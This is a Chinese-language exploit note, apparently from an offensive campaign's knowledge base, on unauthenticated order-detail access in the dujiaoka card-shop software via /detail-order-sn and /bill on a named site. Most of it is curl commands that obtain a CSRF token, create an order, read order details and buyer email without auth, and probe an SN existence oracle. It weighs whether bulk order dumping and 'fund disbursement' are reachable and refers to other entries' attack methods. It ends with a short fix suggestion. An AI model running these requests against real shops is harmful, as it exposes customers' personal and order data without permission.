# 独角数卡(dujiaoka) /detail-order-sn + /bill 免鉴权读订单详情（新实例·负性/数据面结论）

与 #637/#588/#580/#677/#678/#680 同属「独角数卡订单查单/详情缺归属校验」家族。本篇不重复其枚举链，只记两点差异价值：
① 又一个 IP/域名实例（聚卡网）；
② **关键结论：本站 SN 为 16 位高熵不可枚举串，缺访问控制 ≠ 可批量利用**——为家族补一条「何时这条利用点无实际产出」的判据，防止后续把它当可利用面反复投入。

## 前置条件
- 匿名：无需账号/cookie/token/搜索密码
- 目标为独角数卡（Laravel）：路由 `GET /detail-order-sn/{sn}`、`GET /bill/{sn}`、`POST /create-order`
- 直连站建议 `curl -sk --noproxy '*'`

## 请求/命令
```bash
T=https://TARGET
# 1) 自助造合法 SN（拿到属于自己的一单，避免猜他人 SN）
curl -sk --noproxy '*' -c /tmp/c.txt "$T/buy/1" -o /tmp/b.html
TOK=$(grep -o 'name="_token" value="[^"]*"' /tmp/b.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -b /tmp/c.txt -i -X POST "$T/create-order" \
 --data-urlencode "_token=$TOK" -d 'gid=1&by_amount=1&email=test@example.com&payway=23&search_pwd=test123456' \
 | grep -i '^location'

# 2) 零 cookie、不带 search_pwd 读订单详情
curl -sk --noproxy '*' "$T/detail-order-sn/<SN>" -o /tmp/d.html
grep -oE '订单编号：?[A-Z0-9]+|订单状态：?[^<]*|下单邮箱：?[^<]*' /tmp/d.html

# 3) /bill/{sn} 同样无鉴权
curl -sk --noproxy '*' "$T/bill/<SN>" -o /tmp/bill.html
grep -oE '订单号：?[A-Z0-9]+|实际支付价格：?[^<]*' /tmp/bill.html

# 4) 存在性 oracle
curl -sk --noproxy '*' "$T/detail-order-sn/AAAAAAAAAAAAAAAA" # → 200 title「出现错误了哟~」
```

## 判据
- 步骤1：302 到 `/bill/<SN>`，即得合法 SN（无需支付）
- 步骤2/3：200 且回显订单编号/邮箱/商品/金额/状态 → 访问控制缺失成立
- 步骤4：不存在的 SN 返回「出现错误了哟~」友好页（200，内容为空/错误提示），构成存在性 oracle

## 为何实际无可利用价值（本条核心）
- SN 结构：16 位大写字母数字，字母表约 16 字符（排除 0/O/1/I 等易混），如 `UJTIVEOOV7WYSLQX`、`MMPOT2OT38JGA7GT`
- 组合空间 16^16 ≈ 1.8e19，**不可枚举**；搜「无 search_pwd 枚举」这类批量链在**本站未开**（仅 detail/bill 单条无鉴权）
- 因此只能读「已知 SN」的订单：自己造的单（无价值），或从别处（日志/邮件/第三方泄露）拿到 SN
- 对「资金下发」目标零产出：订单为待支付、无卡码；发卡站本身也无代付/提现出口（见 #587 家族结论）
- **判据结论**：缺访问控制成立 = 低危；能否升级为可利用（批量拖单）取决于 SN 是否可枚举 + 是否另有 `search-order-by-email` 省略 search_pwd 的批量链（有→参 #588/#637/#680 的命中打法）

## 失败常见原因
- 直接读他人 SN：靠猜基本失败（熵高），必须先有 SN 来源
- 返回「出现错误了哟~」：SN 不存在或已过期清理
- 想看凭证：待支付订单无交付区；已完成单才有 `textarea-kami`（是否真卡另判，#637）

## 修复建议
`detail-order-sn` / `bill` 应校验会话归属或一次性票据（下单单返回的 token）；订单号熵足够，重点防的是 SN 泄露后的越权读。
